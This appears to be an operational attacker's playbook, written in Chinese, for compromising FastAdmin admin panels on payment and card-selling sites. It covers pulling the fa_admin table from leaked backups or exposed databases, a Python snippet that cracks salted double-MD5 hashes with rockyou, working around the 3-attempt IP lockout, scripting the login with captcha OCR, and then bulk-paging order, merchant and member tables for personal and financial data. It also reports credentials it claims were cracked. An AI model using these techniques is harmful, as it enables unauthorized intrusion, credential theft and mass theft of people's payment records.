# FastAdmin 凭据面：离线爆 hash，绝不在线猜

适用指纹：`/admin/index/login`、`/index.php?s=/admin`、`public/assets/js/backend`，含 Wanlshop / 代付 / 发卡二开。

## 1. 先拿 `fa_admin` 表，爆 hash —— 登录框只留 3 发

FastAdmin 的正确顺序是**先拿库再离线爆**，因为在线猜一次错就是 30 分钟。

- 表：`fa_admin`，关键列 `username` / `nickname` / `password` / `salt` / `loginfailure` / `logintime` / `status`
- 算法：`password = md5( md5(明文) + salt )`，**salt 就在同一行的 `salt` 列**，不用另外找
- 来源：备份 `db.sql` / `*.sql.gz`、phpMyAdmin 导出、`application/database.php`、`.env` 里的 DB 口令 + 可达的 3306

```python
import hashlib
md5 = lambda s: hashlib.md5(s.encode()).hexdigest()
hit = lambda pw, salt: md5(md5(pw) + salt)   # 对 rockyou 逐条算
```

实测：5 个超管全破，几秒内出结果（`admin/aa112233` + 其余 `/123456`）。中文站运营方对 `123456` 的偏爱是真的，
rockyou 前 100 条就覆盖。

> hash 爆不动（`$2a$` / `$argon2`）才转在线，且立刻改走泄露面 / 免密绕过，不要拿 3 发/窗的额度去试。

## 2. IP 锁：不认 `X-Forwarded-For`（与 Spring 后台相反）

失败原文，可直接当指纹：

```json
{"code":0,"msg":"该IP连续密码错误3次，已限制登录30分钟，请在27分钟后重试",
 "data":{"token":"ef35...","retry_after":1620}}
```

- 阈值 **3 发 / 30 分钟**（比常见国产 Spring 后台的 5 发更狠）
- `retry_after` 是剩余秒数，直接拿它排等待，不要自己算
- **换 XFF 清不掉**：`X-Forwarded-For` / `X-Real-IP` / `True-Client-IP` 全试过，锁仍在 ⇒ 锁的是 TCP 对端 IP / `REMOTE_ADDR`
- 对照：同期 Spring 后台（`/admin/auth/login`）的 IP 锁**认 XFF**。所以「换头解 IP 锁」**不能跨框架套用**，必须单发验证后再排预算
- 结论：这 3 发必须全部来自离线已确认的口令

## 3. 登录配方（`__token__` + 图形验证码）

```
GET  /admin/index/login                  # 页面 GET 不要带 X-Requested-With：带了会返回非页面体，抽不到 token
  → 正则 name="__token__"[^>]*value="([0-9a-f]{32})"   # 必须宽松，属性顺序会变
GET  /index.php?s=/captcha               # 同一 cookie jar
  → ddddocr 识别（4 位）
POST /admin/index/login   form:
     __token__=<32hex>&username=<u>&password=<p>&captcha=<4>&google_code=&keeplogin=1
  → {"code":1,...} 成功
```

- `__token__` 与 session 绑定，**取 token 与提交必须同一 cookie jar**，否则永远报 token 错
- `google_code` 字段恒在：它就是 2FA 位，空着提交回的是**密码错误**而不是「需要验证码」—— 别把「有 2FA」误读成「口令错」
- 会话：`PHPSESSID`（约 30 分钟闲置失效）+ `keeplogin`（7 天）。**两者都会在实战间隔里死掉**，落盘 cookie ≠ 能复用，
  必须留带滑块的自动重登脚本，而不是指望旧 cookie

## 4. 进去之后先看钱和商户，不看首页

FastAdmin 二开的 PII 与资金几乎都在支付宝/代付插件表：

- `/admin/alipay/order` —— 订单全表（付款人 / 金额 / 商户单号 / 回调状态），支持 `filter` + `op` + `sort`，200 行/页
- `/admin/alipay/merchant` —— 商户表，常带运营备注（「VPN养号」「卡钱」「BC开机」这类标签直接定性整条通道）
- `/admin/user/user` —— 会员表（往往只有几十条，真正的量在订单表）

按页翻并记 `total` 自证完整性；34 万行 ≈ 1,700 页。
